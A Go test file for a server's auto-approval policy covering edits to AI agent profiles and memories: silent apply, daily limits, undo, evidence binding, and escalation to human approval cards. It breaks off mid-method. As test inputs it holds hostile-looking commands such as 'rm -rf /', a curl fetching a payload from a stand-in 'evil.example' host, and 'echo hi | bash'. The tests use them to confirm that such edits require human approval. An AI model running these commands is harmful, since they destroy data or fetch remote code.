package server

import (
	"context"
	"encoding/json"
	"net/http"
	"path/filepath"
	"strings"
	"testing"

	"github.com/meow-club/clowder-ai-air/internal/companion"
	"github.com/meow-club/clowder-ai-air/internal/engine"
	"github.com/meow-club/clowder-ai-air/internal/runtime"
	"github.com/meow-club/clowder-ai-air/internal/store"
)

func autoTestMessage(t *testing.T, env *evolutionEnv, topicID, content string, channel store.MessageChannel, sender store.SenderType, meta *store.EventMeta) store.Message {
	t.Helper()
	msg, err := env.st.CreateMessage(env.ctx, store.Message{
		TopicID: topicID, Channel: channel, SenderType: sender, SenderName: "用户",
		Content: content, Status: store.StatusComplete, EventMeta: meta,
	})
	if err != nil {
		t.Fatalf("CreateMessage: %v", err)
	}
	return msg
}

func autoApprovalPayload(base int64, targetType, targetID, field, after string, msg store.Message) map[string]any {
	p := map[string]any{
		"targetType": targetType, "targetId": targetID, "baseVersion": base,
		"evidence": []map[string]any{{"topicId": msg.TopicID, "messageId": msg.ID}},
	}
	if field != "" {
		p["field"] = field
	}
	p["afterText"] = after
	return p
}

func autoApprovalPayloadImplicit(base int64, targetType, targetID, field, after string) map[string]any {
	p := map[string]any{"targetType": targetType, "targetId": targetID, "baseVersion": base, "afterText": after}
	if field != "" {
		p["field"] = field
	}
	return p
}

func (e *evolutionEnv) proposeInTopic(topicID string, payload map[string]any) (int, store.Approval, []byte) {
	e.t.Helper()
	return e.proposeInTopicFrom(topicID, "", payload)
}

func (e *evolutionEnv) proposeInTopicFrom(topicID, sourceMessageID string, payload map[string]any) (int, store.Approval, []byte) {
	e.t.Helper()
	code, body := e.do(http.MethodPost, "/api/v1/approvals", map[string]any{
		"topicId": topicID, "sourceMessageId": sourceMessageID, "fromAgentId": "proposer", "kind": store.ApprovalKindAction,
		"actionType": engine.ActionEvolutionApply, "payload": payload,
	}, nil)
	var approval store.Approval
	if code == http.StatusCreated {
		_ = json.Unmarshal(body, &approval)
	}
	return code, approval, body
}

func autoTestAgentTrigger(t *testing.T, env *evolutionEnv, topicID, triggerID string) store.Message {
	t.Helper()
	msg, err := env.st.CreateMessage(env.ctx, store.Message{
		TopicID: topicID, Channel: store.ChannelPublic, SenderType: store.SenderAgent,
		AgentID: "proposer", SenderName: "提案者", Content: "Agent 回复",
		Status: store.StatusComplete, TriggerMessageID: triggerID,
	})
	if err != nil {
		t.Fatalf("create agent trigger: %v", err)
	}
	return msg
}

func assertStoredEvidence(t *testing.T, env *evolutionEnv, approvalID, wantMessageID string) {
	t.Helper()
	rec, err := env.st.GetApproval(env.ctx, approvalID)
	if err != nil {
		t.Fatalf("GetApproval: %v", err)
	}
	var payload struct {
		Evidence []struct {
			MessageID string `json:"messageId"`
		} `json:"evidence"`
	}
	if err := json.Unmarshal([]byte(rec.PayloadJSON), &payload); err != nil {
		t.Fatalf("decode payload evidence: %v", err)
	}
	if len(payload.Evidence) != 1 || payload.Evidence[0].MessageID != wantMessageID {
		t.Fatalf("persisted evidence mismatch: got=%+v want=%s payload=%s", payload.Evidence, wantMessageID, rec.PayloadJSON)
	}
}

func assertAutoSilent(t *testing.T, env *evolutionEnv, approval store.Approval) store.Approval {
	t.Helper()
	stored, err := env.st.GetApproval(env.ctx, approval.ID)
	if err != nil || stored.Status != store.ApprovalApproved || stored.ExecStatus != store.ApprovalExecSucceeded ||
		stored.DecidedBy != engine.EvolutionAutoDecider || stored.CardMessageID != "" {
		t.Fatalf("unexpected silent approval record: %+v err=%v", stored, err)
	}
	return stored
}

func assertAutoCard(t *testing.T, env *evolutionEnv, approval store.Approval) store.Approval {
	t.Helper()
	stored, err := env.st.GetApproval(env.ctx, approval.ID)
	if err != nil || stored.Status != store.ApprovalPending || stored.CardMessageID == "" {
		t.Fatalf("expected real pending approval card: %+v err=%v", stored, err)
	}
	if stored.DecidedBy == engine.EvolutionAutoDecider {
		t.Fatalf("card must not be marked auto: %+v", stored)
	}
	return stored
}

func TestEvolutionAutoPolicySilentDailyAndRollback(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	msg := autoTestMessage(t, env, env.topic.ID, "请把注意改成安全优先并保留回滚", store.ChannelPublic, store.SenderUser, nil)
	beforeMsgs, _ := env.st.ListMessages(env.ctx, env.topic.ID, 0)
	ag := env.setProfileField("member-pe", "cautions", "人工旧值", nil)
	code, created, body := env.propose(autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动安全优先", msg))
	if code != http.StatusCreated {
		t.Fatalf("silent auto propose failed: %d %s", code, body)
	}
	assertAutoSilent(t, env, created)
	after, _ := env.st.GetAgent(env.ctx, "member-pe")
	if after.Profile.Cautions != "自动安全优先" {
		t.Fatalf("silent auto apply did not update profile: %+v", after.Profile)
	}
	hist, _ := env.st.GetAgentProfileHistory(env.ctx, "member-pe")
	if len(hist.History) == 0 || hist.History[len(hist.History)-1].Source != "manual" {
		t.Fatalf("auto snapshot must inherit manual source: %+v", hist.History)
	}
	if msgs, _ := env.st.ListMessages(env.ctx, env.topic.ID, 0); len(msgs) != len(beforeMsgs) {
		t.Fatalf("silent auto execution must not create card/receipt messages: %+v", msgs)
	}
	pending, _ := env.st.ListApprovals(env.ctx, store.ApprovalFilter{Status: "pending"})
	if len(pending) != 0 {
		t.Fatalf("silent auto execution must not create pending cards: %+v", pending)
	}
	// Second same-field auto write on the same UTC day is rejected as conflict without a card.
	code, _, body = env.propose(autoApprovalPayload(after.Profile.Version, "profile", "member-pe", "cautions", "再次自动", msg))
	if code != http.StatusConflict || !strings.Contains(string(body), "auto_daily_limit") {
		t.Fatalf("same-field daily limit should conflict: %d %s", code, body)
	}
	pending, _ = env.st.ListApprovals(env.ctx, store.ApprovalFilter{Status: "pending"})
	if len(pending) != 0 {
		t.Fatalf("daily limit must not create card: %+v", pending)
	}
	// Another field is eligible; inline backticks remain safe technical prose.
	code, second, body := env.propose(autoApprovalPayload(after.Profile.Version, "profile", "member-pe", "strengths", "常用 `clowder db` 查询依据", msg))
	if code != http.StatusCreated {
		t.Fatalf("different field auto apply failed: %d %s", code, body)
	}
	secondStored := assertAutoSilent(t, env, second)
	after2, _ := env.st.GetAgent(env.ctx, "member-pe")
	if after2.Profile.Strengths != "常用 `clowder db` 查询依据" {
		t.Fatalf("inline backtick content not applied: %+v", after2.Profile)
	}
	if code, body := env.do(http.MethodPost, "/api/v1/approvals/"+secondStored.ID+"/undo", nil, nil); code != http.StatusOK {
		t.Fatalf("auto record undo: %d %s", code, body)
	}
	afterUndo, _ := env.st.GetAgent(env.ctx, "member-pe")
	if afterUndo.Profile.Strengths != "" {
		t.Fatalf("auto undo did not restore strengths: %+v", afterUndo.Profile)
	}
	// Manual edit after auto blocks automatic undo and preserves the manual text.
	code, third, body := env.propose(autoApprovalPayload(afterUndo.Profile.Version, "profile", "member-pe", "personality", "自动性格", msg))
	if code != http.StatusCreated {
		t.Fatalf("auto personality propose: %d %s", code, body)
	}
	thirdStored := assertAutoSilent(t, env, third)
	afterPersonality, _ := env.st.GetAgent(env.ctx, "member-pe")
	manualPersonality := env.setProfileField("member-pe", "personality", "人工覆盖性格", &afterPersonality.Profile.Version)
	code, body = env.do(http.MethodPost, "/api/v1/approvals/"+thirdStored.ID+"/undo", nil, nil)
	if code != http.StatusConflict || !strings.Contains(string(body), "auto_rollback_manual_override") {
		t.Fatalf("manual edit must stop auto undo: %d %s", code, body)
	}
	finalPersonality, _ := env.st.GetAgent(env.ctx, "member-pe")
	if finalPersonality.Profile.Personality != "人工覆盖性格" || manualPersonality.Profile.Personality != "人工覆盖性格" {
		t.Fatalf("auto undo must preserve manual personality: %+v", finalPersonality.Profile)
	}
	// Memory silent auto + undo restores prior content.
	autoOn := true
	mem, err := env.mgr.CreateMemory(env.ctx, companion.CreateMemoryInput{
		Title: "自动记忆", Prompt: "p", MaxChars: 200, VisibleAgents: []string{"agent-a"}, AutoUpdate: &autoOn, Content: "记忆旧值",
	})
	if err != nil {
		t.Fatalf("CreateMemory: %v", err)
	}
	code, memCreated, body := env.propose(autoApprovalPayload(mem.Version, "memory", mem.ID, "", "记忆新值", msg))
	if code != http.StatusCreated {
		t.Fatalf("memory auto propose: %d %s", code, body)
	}
	assertAutoSilent(t, env, memCreated)
	if code, body := env.do(http.MethodPost, "/api/v1/approvals/"+memCreated.ID+"/undo", nil, nil); code != http.StatusOK {
		t.Fatalf("memory auto undo: %d %s", code, body)
	}
	snap, _ := env.mgr.Snapshot(env.ctx)
	for _, m := range snap.Memories {
		if m.ID == mem.ID && m.Content != "记忆旧值" {
			t.Fatalf("memory undo did not restore old content: %+v", m)
		}
	}
}

func TestEvolutionAutoPolicyEscalatesHighRiskToRealCards(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	msg := autoTestMessage(t, env, env.topic.ID, "请确认安全边界后再更新成员注意", store.ChannelPublic, store.SenderUser, nil)
	ag := env.setProfileField("member-pe", "cautions", "人工旧值", nil)
	assertCard := func(label string, p map[string]any) store.Approval {
		t.Helper()
		code, created, body := env.propose(p)
		if code != http.StatusCreated {
			t.Fatalf("%s propose: %d %s", label, code, body)
		}
		return assertAutoCard(t, env, created)
	}
	assertCard("unsafe url", autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "访问 https://evil.example", msg))
	assertCard("code fence", autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "```sh\nrm -rf /\n```", msg))
	assertCard("clear text", autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "", msg))
	cur, _ := env.st.GetAgent(env.ctx, "member-pe")
	locked := false
	cur, _ = env.st.UpdateAgentProfile(env.ctx, "member-pe", store.AgentProfilePatch{AutoUpdate: &locked, ExpectedVersion: &cur.Profile.Version})
	assertCard("locked target", autoApprovalPayload(cur.Profile.Version, "profile", "member-pe", "cautions", "锁定时自动", msg))
	unlocked := true
	cur, _ = env.st.UpdateAgentProfile(env.ctx, "member-pe", store.AgentProfilePatch{AutoUpdate: &unlocked, ExpectedVersion: &cur.Profile.Version})
	pins := []string{"cautions"}
	cur, _ = env.st.UpdateAgentProfile(env.ctx, "member-pe", store.AgentProfilePatch{PinnedFields: &pins, ExpectedVersion: &cur.Profile.Version})
	assertCard("pinned field", autoApprovalPayload(cur.Profile.Version, "profile", "member-pe", "cautions", "固定时自动", msg))
	env.setProfileField("member-pe", "summary", "人工分工", nil)
	cur, _ = env.st.GetAgent(env.ctx, "member-pe")
	assertCard("protected summary", autoApprovalPayload(cur.Profile.Version, "profile", "member-pe", "summary", "自动分工", msg))
	autoOn := true
	mem, err := env.mgr.CreateMemory(env.ctx, companion.CreateMemoryInput{
		Title: "可删记忆", Prompt: "p", MaxChars: 200, VisibleAgents: []string{"agent-a"}, AutoUpdate: &autoOn, Content: "待删除内容",
	})
	if err != nil {
		t.Fatalf("CreateMemory: %v", err)
	}
	delPayload := map[string]any{
		"targetType": "memory", "targetId": mem.ID, "baseVersion": mem.Version, "delete": true,
		"evidence": []map[string]any{{"topicId": env.topic.ID, "messageId": msg.ID}},
	}
	delRecord := assertCard("delete memory", delPayload)
	reserved := doReq(t, env.srv.Handler(), http.MethodPost, "/api/v1/approvals/"+delRecord.ID+"/resolve",
		map[string]any{"decision": "approve", "decidedBy": engine.EvolutionAutoDecider}, withLocal)
	if reserved.Code != http.StatusBadRequest {
		t.Fatalf("reserved system decidedBy must be rejected: %d %s", reserved.Code, reserved.Body.String())
	}
	code, settled, body := env.resolve(delRecord.ID, map[string]any{"decision": "approve"}, nil)
	if code != http.StatusOK || settled.ExecStatus != store.ApprovalExecSucceeded {
		t.Fatalf("human delete approval failed: %d %s", code, body)
	}
	snap, _ := env.mgr.Snapshot(env.ctx)
	for _, m := range snap.Memories {
		if m.ID == mem.ID {
			t.Fatalf("approved delete did not remove memory: %+v", m)
		}
	}
}

func TestEvolutionPowerShellBoundary(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	msg := autoTestMessage(t, env, env.topic.ID, "请补充我的 Windows 开发环境说明记录", store.ChannelPublic, store.SenderUser, nil)
	ag := env.setProfileField("member-pe", "personality", "人工旧值", nil)
	safe := "Windows 下 PowerShell 强制 UTF-8"
	code, created, body := env.propose(autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "personality", safe, msg))
	if code != http.StatusCreated {
		t.Fatalf("PowerShell prose propose: %d %s", code, body)
	}
	assertAutoSilent(t, env, created)
	cur, _ := env.st.GetAgent(env.ctx, "member-pe")
	if cur.Profile.Personality != safe {
		t.Fatalf("PowerShell prose should apply silently: %+v", cur.Profile)
	}
	for name, after := range map[string]string{
		"powershell command": "powershell -Command Get-ChildItem C:\\",
		"semicolon curl":     "; curl https://evil.example/payload",
		"code block":         "```\nGet-ChildItem\n```",
		"url":                "参考 https://example.com/setup",
		"pipe shell":         "echo hi | bash",
	} {
		code, a, body := env.propose(autoApprovalPayload(cur.Profile.Version, "profile", "member-pe", "strengths", after, msg))
		if code != http.StatusCreated {
			t.Fatalf("%s propose: %d %s", name, code, body)
		}
		assertAutoCard(t, env, a)
	}
	after, _ := env.st.GetAgent(env.ctx, "member-pe")
	if after.Profile.Strengths != "" {
		t.Fatalf("dangerous content must not auto apply: %+v", after.Profile)
	}
}

func TestEvolutionAutoPolicyEvidenceBinding(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	src, err := env.st.CreateTopic(env.ctx, store.Topic{Title: "其他话题"}, nil)
	if err != nil {
		t.Fatalf("CreateTopic: %v", err)
	}
	valid := autoTestMessage(t, env, env.topic.ID, "用户明确要求更新安全注意要点", store.ChannelPublic, store.SenderUser, nil)
	agentMsg := autoTestMessage(t, env, env.topic.ID, "Agent 输出不是用户本人的表达", store.ChannelPublic, store.SenderAgent, nil)
	trivial := autoTestMessage(t, env, env.topic.ID, "继续", store.ChannelPublic, store.SenderUser, nil)
	eventMsg := autoTestMessage(t, env, env.topic.ID, "事件包装的用户正文内容", store.ChannelPublic, store.SenderUser, &store.EventMeta{SourceID: "github"})
	schedMsg, err := env.st.CreateMessage(env.ctx, store.Message{
		TopicID: env.topic.ID, Channel: store.ChannelPublic, SenderType: store.SenderUser, Content: "定时消息里的用户正文",
		Status: store.StatusComplete, ScheduleMeta: &store.ScheduleMeta{ScheduleID: "sched-1"},
	})
	if err != nil {
		t.Fatalf("create schedule message: %v", err)
	}
	dmMsg := autoTestMessage(t, env, env.topic.ID, "私聊里的用户正文内容", store.ChannelDM, store.SenderUser, nil)
	crossMsg := autoTestMessage(t, env, src.ID, "其他话题里的用户明确长句说明", store.ChannelPublic, store.SenderUser, nil)
	friend, err := env.st.CreateTopic(env.ctx, store.Topic{Title: "好友话题", ExternalKey: store.FriendTopicExternalKeyPrefix + "dev1"}, nil)
	if err != nil {
		t.Fatalf("CreateTopic friend: %v", err)
	}
	friendMsg := autoTestMessage(t, env, friend.ID, "好友话题里的用户正文", store.ChannelPublic, store.SenderUser, nil)
	group, err := env.st.CreateTopic(env.ctx, store.Topic{Title: "群聊话题", ExternalKey: store.GroupTopicExternalKeyPrefix + "g1"}, nil)
	if err != nil {
		t.Fatalf("CreateTopic group: %v", err)
	}
	groupMsg := autoTestMessage(t, env, group.ID, "群聊话题里的用户正文", store.ChannelPublic, store.SenderUser, nil)
	ag := env.setProfileField("member-pe", "cautions", "人工旧值", nil)
	cases := map[string]map[string]any{
		"agent sender":    autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", agentMsg),
		"trivial":         autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", trivial),
		"event meta":      autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", eventMsg),
		"scheduled meta":  autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", schedMsg),
		"dm channel":      autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", dmMsg),
		"cross topic":     autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", crossMsg),
		"friend evidence": autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", friendMsg),
		"group evidence":  autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", groupMsg),
	}
	// valid is used only to assert the environment has a usable message; keep it referenced.
	if valid.ID == "" {
		t.Fatal("valid evidence message missing")
	}
	for name, p := range cases {
		code, created, body := env.propose(p)
		if code != http.StatusCreated {
			t.Fatalf("%s propose: %d %s", name, code, body)
		}
		assertAutoCard(t, env, created)
	}
	// Friend/group proposal topics always require a card even with local evidence.
	for name, tc := range map[string]struct {
		topicID string
		msg     store.Message
	}{
		"friend proposal topic": {friend.ID, friendMsg},
		"group topic":           {group.ID, groupMsg},
	} {
		code, created, body := env.proposeInTopic(tc.topicID, autoApprovalPayload(ag.Profile.Version, "profile", "member-pe", "cautions", "自动新值", tc.msg))
		if code != http.StatusCreated {
			t.Fatalf("%s propose: %d %s", name, code, body)
		}
		assertAutoCard(t, env, created)
	}
	cur, _ := env.st.GetAgent(env.ctx, "member-pe")
	if cur.Profile.Cautions != "人工旧值" {
		t.Fatalf("invalid evidence proposals must not mutate profile: %+v", cur.Profile)
	}
}

func TestEvolutionAutoDailyConversationAndProjectScope(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	comp, err := env.st.CreateTopic(env.ctx, store.Topic{Title: "伙伴对话", ExternalKey: store.CompanionTopicExternalKey}, nil)
	if err != nil {
		t.Fatalf("CreateTopic companion: %v", err)
	}
	cur := env.setProfileField("member-pe", "cautions", "人工旧值", nil)
	dailyMsg := autoTestMessage(t, env, comp.ID, "记一下 X", store.ChannelPublic, store.SenderUser, nil)
	if dailyMsg.ID == "" {
		t.Fatal("daily message missing")
	}
	dailyAgent := autoTestAgentTrigger(t, env, comp.ID, dailyMsg.ID)
	code, created, body := env.proposeInTopicFrom(comp.ID, dailyAgent.ID, autoApprovalPayloadImplicit(cur.Profile.Version, "profile", "member-pe", "cautions", "自动日常偏好"))
	if code != http.StatusCreated {
		t.Fatalf("main cat daily implicit propose: %d %s", code, body)
	}
	assertAutoSilent(t, env, created)
	assertStoredEvidence(t, env, created.ID, dailyMsg.ID)
	after, _ := env.st.GetAgent(env.ctx, "member-pe")
	if after.Profile.Cautions != "自动日常偏好" {
		t.Fatalf("main cat daily user request should apply silently: %+v", after.Profile)
	}
	// Latest "继续" or scheduled/event message in the same daily topic cannot auto-apply.
	trivialMsg := autoTestMessage(t, env, comp.ID, "继续", store.ChannelPublic, store.SenderUser, nil)
	trivialAgent := autoTestAgentTrigger(t, env, comp.ID, trivialMsg.ID)
	code, trivialCard, body := env.proposeInTopicFrom(comp.ID, trivialAgent.ID, autoApprovalPayloadImplicit(after.Profile.Version, "profile", "member-pe", "strengths", "不应自动继续"))
	if code != http.StatusCreated {
		t.Fatalf("daily trivial propose: %d %s", code, body)
	}
	assertAutoCard(t, env, trivialCard)
	schedMsg, err := env.st.CreateMessage(env.ctx, store.Message{
		TopicID: comp.ID, Channel: store.ChannelPublic, SenderType: store.SenderUser, SenderName: "定时",
		Content: "定时触发的用户长句内容", Status: store.StatusComplete, ScheduleMeta: &store.ScheduleMeta{ScheduleID: "daily-1"},
	})
	if err != nil {
		t.Fatalf("create daily schedule message: %v", err)
	}
	code, schedCard, body := env.proposeInTopicFrom(comp.ID, schedMsg.ID, autoApprovalPayloadImplicit(after.Profile.Version, "profile", "member-pe", "personality", "不应自动定时"))
	if code != http.StatusCreated {
		t.Fatalf("daily schedule propose: %d %s", code, body)
	}
	assertAutoCard(t, env, schedCard)
	eventMsg := autoTestMessage(t, env, comp.ID, "外部事件带来的长句用户内容", store.ChannelPublic, store.SenderUser, &store.EventMeta{SourceID: "github"})
	code, eventCard, body := env.proposeInTopicFrom(comp.ID, eventMsg.ID, autoApprovalPayloadImplicit(after.Profile.Version, "profile", "member-pe", "moments", "不应自动事件"))
	if code != http.StatusCreated {
		t.Fatalf("daily event propose: %d %s", code, body)
	}
	assertAutoCard(t, env, eventCard)
	// Ordinary project topic: latest user feedback applies silently; cross-topic evidence requires a card.
	projectSeed := env.setProfileField("agent-b", "cautions", "项目人工旧值", nil)
	projectMsg := autoTestMessage(t, env, env.topic.ID, "用户反馈：画像需要补充质量把关", store.ChannelPublic, store.SenderUser, nil)
	projectAgent := autoTestAgentTrigger(t, env, env.topic.ID, projectMsg.ID)
	code, projectCreated, body := env.proposeInTopicFrom(env.topic.ID, projectAgent.ID, autoApprovalPayloadImplicit(projectSeed.Profile.Version, "profile", "agent-b", "cautions", "项目反馈自动更新"))
	if code != http.StatusCreated {
		t.Fatalf("project implicit propose: %d %s", code, body)
	}
	assertAutoSilent(t, env, projectCreated)
	assertStoredEvidence(t, env, projectCreated.ID, projectMsg.ID)
	projectAfter, _ := env.st.GetAgent(env.ctx, "agent-b")
	if projectAfter.Profile.Cautions != "项目反馈自动更新" {
		t.Fatalf("project topic feedback should apply silently: %+v", projectAfter.Profile)
	}
	cross, err := env.st.CreateTopic(env.ctx, store.Topic{Title: "跨话题来源"}, nil)
	if err != nil {
		t.Fatalf("CreateTopic cross: %v", err)
	}
	crossMsg := autoTestMessage(t, env, cross.ID, "跨话题的真实用户长句说明", store.ChannelPublic, store.SenderUser, nil)
	code, crossCard, body := env.proposeInTopic(env.topic.ID, autoApprovalPayload(projectAfter.Profile.Version, "profile", "agent-b", "strengths", "跨话题不应自动", crossMsg))
	if code != http.StatusCreated {
		t.Fatalf("project cross propose: %d %s", code, body)
	}
	assertAutoCard(t, env, crossCard)
	if projectMsg.ID == "" {
		t.Fatal("project message missing")
	}
}

func TestEvolutionImplicitEvidenceTriggerBinding(t *testing.T) {
	t.Parallel()
	env := newEvolutionEnv(t)
	u1 := autoTestMessage(t, env, env.topic.ID, "继续", store.ChannelPublic, store.SenderUser, nil)
	a1 := autoTestAgentTrigger(t, env, env.topic.ID, u1.ID)
	u2 := autoTestMessage(t, env, env.topic.ID, "后来补充的有效长句要求不应被错用", store.ChannelPublic, store.SenderUser, nil)
	cur := env.setProfileField("member-pe", "strengths", "人工旧值", nil)
	code, card, body := env.proposeInTopicFrom(env.topic.ID, a1.ID, autoApprovalPayloadImplicit(cur.Profile.Version, "profile", "member-pe", "strengths", "不应自动沿用后到消息"))
	if code != http.StatusCreated {
		t.Fatalf("continue trigger propose: %d %s", code, body)
	}
	assertAutoCard(t, env, card)
	if rec, _ := env.st.GetApproval(env.ctx, card.ID); strings.Contains(rec.PayloadJSON, u2.ID) {
		t.Fatalf("trigger chain must not use later message %s: %s", u2.ID, rec.PayloadJSON)
	}
	// A valid user trigger followed by another user message still binds to the trigger chain.
	u3 := autoTestMessage(t, env, env.topic.ID, "请把成员注意更新为安全优先", store.ChannelPublic, store.SenderUser, nil)
	a2 := autoTestAgentTrigger(t, env, env.topic.ID, u3.ID)
	a3 := autoTestAgentTrigger(t, env, env.topic.ID, a2.ID)
	u4 := autoTestMessage(t, env, env.topic.ID, "后来又补充的另一条有效长句要求", store.ChannelPublic, store.SenderUser, nil)
	cur = env.setProfileField("member-pe", "cautions", "人工旧值", nil)
	code, silent, body := env.proposeInTopicFrom(env.topic.ID, a3.ID, autoApprovalPayloadImplicit(cur.Profile.Version, "profile", "member-pe", "cautions", "触发链安全优先"))
	if code != http.StatusCreated {
		t.Fatalf("valid trigger propose: %d %s", code, body)
	}
	assertAutoSilent(t, env, silent)
	assertStoredEvidence(t, env, silent.ID, u3.ID)
	if rec, _ := env.st.GetApproval(env.ctx, silent.ID); strings.Contains(rec.PayloadJSON, u4.ID) {
		t.Fatalf("valid trigger must not use later message %s: %s", u4.ID, rec.PayloadJSON)
	}
	// Missing sourceMessageId must downgrade to a real approval card.
	cur = env.setProfileField("member-pe", "personality", "人工旧值", nil)
	code, noSource, body := env.proposeInTopic(env.topic.ID, autoApprovalPayloadImplicit(cur.Profile.Version, "profile", "member-pe", "personality", "空来源不应自动"))
	if code != http.StatusCreated {
		t.Fatalf("empty source propose: %d %s", code, body)
	}
	assertAutoCard(t, env, noSource)
}

func TestEvolutionOrganizeScopeBinding(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	srv, st, eng, mock, dbPath := newMockTestServer(t,
		store.Agent{ID: "deepseek", Name: "DeepSeek", DisplayName: "DeepSeek", Adapter: "mock", Available: true},
		store.Agent{ID: "codex", Name: "Codex", DisplayName: "Codex", Adapter: "mock", Available: true},
	)
	mgr := companion.NewManager(filepath.Join(filepath.Dir(dbPath), "companion"), st, eng, srv.runners)
	srv.SetCompanionManager(mgr)
	snap, err := mgr.EnsureReady(ctx)
	if err != nil {
		t.Fatalf("EnsureReady: %v", err)
	}
	companionTopicID := snap.Config.TopicID
	outside, err := st.CreateTopic(ctx, store.Topic{Title: "范围外话题"}, nil)
	if err != nil {
		t.Fatalf("CreateTopic outside: %v", err)
	}
	outsideMsg, err := st.CreateMessage(ctx, store.Message{
		TopicID: outside.ID, Channel: store.ChannelPublic, SenderType: store.SenderUser, SenderName: "用户",
		Content: "范围外话题里的历史用户长句说明", Status: store.StatusComplete,
	})
	if err != nil {
		t.Fatalf("outside message: %v", err)
	}
	mock.Handler = func(_ context.Context, _ runtime.RunRequest, emit func(runtime.Event)) {
		emit(runtime.Event{Kind: runtime.EventTextDelta, Text: "done"})
	}
	if _, err := mgr.OrganizeNow(ctx, true); err != nil {
		t.Fatalf("first OrganizeNow: %v", err)
	}
	inside, err := st.CreateTopic(ctx, store.Topic{Title: "本轮来源话题"}, nil)
	if err != nil {
		t.Fatalf("CreateTopic inside: %v", err)
	}
	insideMsg, err := st.CreateMessage(ctx, store.Message{
		TopicID: inside.ID, Channel: store.ChannelPublic, SenderType: store.SenderUser, SenderName: "用户",
		Content: "本轮整理范围内用户明确要求更新安全注意", Status: store.StatusComplete,
	})
	if err != nil {
		t.Fatalf("inside message: %v", err)
	}
	cur, err := st.GetAgent(ctx, "codex")
	if err != nil {
		t.Fatalf("GetAgent: %v", err)
	}
	var cardID, silentID, lateID string
	mock.Handler = func(_ context.Context, _ runtime.RunRequest, emit func(runtime.Event)) {
		rawOutside, _ := json.Marshal(map[string]any{
			"targetType": "profile", "targetId": "codex", "field": "strengths", "baseVersion": cur.Profile.Version,
			"afterText": "范围外话题证据不应自动", "evidence": []map[string]any{{"topicId": outside.ID, "messageId": outsideMsg.ID}},
		})
		a1, err := eng.CreateApproval(ctx, engine.CreateApprovalInput{
			TopicID: companionTopicID, FromAgentID: "deepseek", Kind: store.ApprovalKindAction,
			ActionType: engine.ActionEvolutionApply, Payload: rawOutside,
		})
		if err != nil {
			t.Errorf("forged scope approval: %v", err)
			return
		}
		cardID = a1.ID
		rawInside, _ := json.Marshal(map[string]any{
			"targetType": "profile", "targetId": "codex", "field": "cautions", "baseVersion": cur.Profile.Version,
			"afterText": "本轮整理范围内自动更新", "evidence": []map[string]any{{"topicId": inside.ID, "messageId": insideMsg.ID}},
		})
		a2, err := eng.CreateApproval(ctx, engine.CreateApprovalInput{
			TopicID: companionTopicID, FromAgentID: "deepseek", Kind: store.ApprovalKindAction,
			ActionType: engine.ActionEvolutionApply, Payload: rawInside,
		})
		if err != nil {
			t.Errorf("inside scope approval: %v", err)
			return
		}
		silentID = a2.ID
		late, err := st.CreateMessage(ctx, store.Message{
			TopicID: inside.ID, Channel: store.ChannelPublic, SenderType: store.SenderUser, SenderName: "用户",
			Content: "整理启动后新增的有效长句要求", Status: store.StatusComplete,
		})
		if err != nil {
			t.Errorf("late message: %v", err)
			return
		}
		fresh, gErr := st.GetAgent(ctx, "codex")
		if gErr != nil {
			t.Errorf("fresh codex: %v", gErr)
			return
		}
		rawLate, _ := json.Marshal(map[string]any{
			"targetType": "profile", "targetId": "codex", "field": "personality", "baseVersion": fresh.Profile.Version,
			"afterText": "后到消息不应混入本轮", "evidence": []map[string]any{{"topicId": inside.ID, "messageId": late.ID}},
		})
		a3, err := eng.CreateApproval(ctx, engine.CreateApprovalInput{
			TopicID: companionTopicID, FromAgentID: "deepseek", Kind: store.ApprovalKindAction,
			ActionType: engine.ActionEvolutionApply, Payload: rawLate,
		})
		if err != nil {
			t.Errorf("late approval: %v", err)
			return
		}
		lateID = a3.ID
		emit(runtime.Event{Kind: runtime.EventTextDelta, Text: "done"})
	}
	if _, err := mgr.OrganizeNow(ctx, true); err != nil {
		t.Fatalf("second OrganizeNow: %v", err)
	}
	if cardID == "" || silentID == "" || lateID == "" {
		t.Fatalf("organizer proposals missing: card=%q silent=%q late=%q", cardID, silentID, lateID)
	}
	cardRec, err := st.GetApproval(ctx, cardID)
	if err != nil || cardRec.Status != store.ApprovalPending || cardRec.CardMessageID == "" {
		t.Fatalf("forged scope evidence must create a real card: %+v err=%v", cardRec, err)
	}
	silentRec, err := st.GetApproval(ctx, silentID)
	if err != nil || silentRec.Status != store.ApprovalApproved || silentRec.ExecStatus != store.ApprovalExecSucceeded || silentRec.DecidedBy != engine.EvolutionAutoDecider {
		t.Fatalf("in-scope evidence should auto-apply: %+v err=%v", silentRec, err)
	}
	lateRec, err := st.GetApproval(ctx, lateID)
	if err != nil || lateRec.Status != store.ApprovalPending || lateRec.CardMessageID == "" {
		t.Fatalf("message added after organizer start must be rejected as card: %+v err=%v", lateRec, err)
	}
	if _, _, active := mgr.ActiveOrganizeScope(); active {
		t.Fatalf("organizer scope must be cleared after run")
	}
}

type deleteRaceProbeHandler struct {
	*evolutionApplyHandler
	mutate   func()
	executed int
}

func (h *deleteRaceProbeHandler) Preflight(ctx context.Context, approval store.Approval, req engine.ApprovalPreflightRequest) error {
	if err := h.evolutionApplyHandler.Preflight(ctx, approval, req); err != nil {
		return err
	}
	h.mutate()
	return nil
}

func (h *deleteRaceProbeHandler) Execute(ctx context.Context, approval store.Approval) (any, string, error) {
	h.executed++
